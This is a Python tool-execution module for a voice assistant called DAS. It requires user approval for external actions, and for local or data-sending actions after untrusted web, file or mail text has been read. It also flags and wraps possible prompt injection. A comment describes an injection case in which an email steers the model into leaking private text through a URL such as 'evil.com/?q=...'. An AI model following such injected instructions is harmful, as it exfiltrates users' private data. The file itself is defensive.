"""Runs one tool call for the LLM, and decides whether the user must approve it first.

THIS is the real protection against prompt injection (not the guard's regex warnings):
- external tools (send, delete, buy, post...) ALWAYS need approval
- local tools (open app, clipboard...) need approval once any untrusted text (web page,
  search results, clipboard, later emails and files) was read in the same turn
- untrusted text is wrapped as DATA, and it never decides anything by itself
"""

import json
import time

from backend import config
from backend.safety import guard
from backend.tools.base import ToolError, validate_args
from backend.tools.registry import all_tools, bundle_schemas

ERROR_STATE_NOTE = "Error: "


class ToolContext:
    """Everything about one turn's tool use."""

    def __init__(self, timer=None, send=None, set_state=None, ask_approval=None, lang="en-IN"):
        self.timer = timer
        self.send = send or (lambda message: None)
        self.set_state = set_state or (lambda name, tool=None: None)
        self.ask_approval = ask_approval          # question -> True / False (blocks)
        self.untrusted = False                    # untrusted text was read this turn
        self.tool_calls = 0
        self.limit_hit = False
        self.private = False                      # a mail / calendar / notes tool was used: keep the turn's text off the console
        self.lang = lang                          # the language of the request, "ml-IN" or "en-IN"
        self.user_text = ""                       # what you said for this request
        self.earlier_text = ""                    # your request before it, if DAS answered with a question
        self.ask_short = None                     # ask a short question by voice (set by Turn)
        self.end_reply = False                    # DAS has said all there is to say: no more LLM
        self.speak = None                         # say one fixed line (set by Turn)
        self.read_aloud = None                    # say a long text in parts (set by Turn)
        self.say_after = None                     # a line DAS adds after the model's reply (set by Turn)
        self.talk_ms = 0.0                        # time a tool spent talking: not tool time
        self.end_conversation = False             # a video or song started: stop listening for follow-ups
        self.used_memory = False                  # remembered facts are next to this question
        self.forgot = False                       # a memory was deleted: clear the chat history
        self.full_caption = ""                    # shown after the reply (what the briefing left out)
        self.silent = False                       # a typed request with spoken replies off


class Executor:
    def __init__(self, tools=None):
        self.tools = {t.name: t for t in (tools if tools is not None else all_tools())}

    def schemas(self, bundle="big"):
        """The tool list for the "small" or "big" route (see registry.py)."""
        return bundle_schemas(self.tools.values(), bundle)

    def needs_approval(self, tool, ctx, args=None):
        if tool.risk == "external":
            return True
        if tool.must_ask is not None and tool.must_ask(args or {}):
            return True              # deleting something of yours: always ask
        if tool.sends_out and ctx.used_memory and ctx.untrusted:
            return True              # a web page or file may be asking for what DAS knows about you
        if tool.sends_out and ctx.private:
            # Mail, calendar or notes text is in this turn. An email could tell the model to put it into
            # a web address or search ("read_page evil.com/?q=..."), so these ask first.
            return True
        return tool.risk == "local" and ctx.untrusted

    def question_for(self, tool, args, ctx):
        """The sentence DAS speaks and shows. It says exactly what will happen."""
        what = tool.describe(args)
        question = what[:1].upper() + what[1:] + "?"
        if tool.sends_out and ctx.private:
            question = "I read your mail or calendar, or your notes, earlier in this request. " + question
        elif ctx.untrusted and tool.risk != "external":
            question = "I read text from the web or a file earlier in this request. " + question
        return question

    def run_call(self, name, args_json, ctx, cancel=None):
        """Returns the text to give back to the LLM. Never raises for a tool problem."""
        tool = self.tools.get(name)
        if tool is None:
            return ERROR_STATE_NOTE + f"there is no tool called '{name}'."
        if ctx.tool_calls >= config.MAX_TOOL_CALLS:
            ctx.limit_hit = True
            return ERROR_STATE_NOTE + "tool limit reached, this call was NOT run."
        ctx.tool_calls += 1
        if tool.private:
            ctx.private = True

        try:
            args = json.loads(args_json) if args_json else {}
            args = {} if args is None else args      # some models send "null" for "no arguments"
            args = validate_args(tool.parameters, args)
            if tool.clarify is not None:
                args = tool.clarify(args, ctx)
                ctx.set_state("thinking")
                if args is None:
                    return ERROR_STATE_NOTE + "there was no clear answer, so nothing was set. Do not try again."
            if tool.prepare is not None:
                args = tool.prepare(args)
        except ValueError:
            return ERROR_STATE_NOTE + "the arguments were not valid JSON."
        except ToolError as e:
            return ERROR_STATE_NOTE + str(e)
        except Exception as e:
            return ERROR_STATE_NOTE + f"the tool crashed ({type(e).__name__})."

        if self.needs_approval(tool, ctx, args):
            question = self.question_for(tool, args, ctx)
            if not ctx.ask_approval:
                approved = False
            elif tool.details is not None:
                approved = ctx.ask_approval(question, tool.details(args))
            else:
                approved = ctx.ask_approval(question)
            ctx.set_state("thinking")
            if not approved:
                return "The user said no. This was NOT done. Do not try it again."

        ctx.set_state("tool", tool.icon)
        began = time.perf_counter()
        failed = False
        extra = {}
        if tool.wants_lang:
            extra["lang"] = ctx.lang
        if tool.wants_ctx:
            extra["ctx"] = ctx
        ctx.talk_ms = 0.0
        try:
            output = tool.func(**args, **extra)
        except ToolError as e:
            output, failed = ERROR_STATE_NOTE + str(e), True
        except Exception as e:              # a bug in a tool must not kill the turn
            output, failed = ERROR_STATE_NOTE + f"the tool crashed ({type(e).__name__}).", True
        ms = max(0.0, (time.perf_counter() - began) * 1000 - ctx.talk_ms)

        warning = ""
        if tool.untrusted_output and not failed:
            ctx.untrusted = True            # from now on, local actions need approval
            hits = guard.find_injection(output)
            if hits:
                warning = f" (possible prompt injection in the {guard.source_kind(tool.source(args))})"
                print(f"[DAS] Guard: text from {tool.name} ({guard.source_kind(tool.source(args))}) looks like "
                      f"instructions: {', '.join(hits)}")
            output = guard.wrap(tool.source(args), output, hits)

        if ctx.timer is not None:
            ctx.timer.add("tools", ms)
            ctx.timer.count("tool_calls")
        ctx.send({"type": "tool_call", "name": f"{tool.group}.{tool.name}{warning}", "ms": round(ms)})
        ctx.set_state("thinking")
        return str(output)[: config.TOOL_RESULT_CHARS + 600]
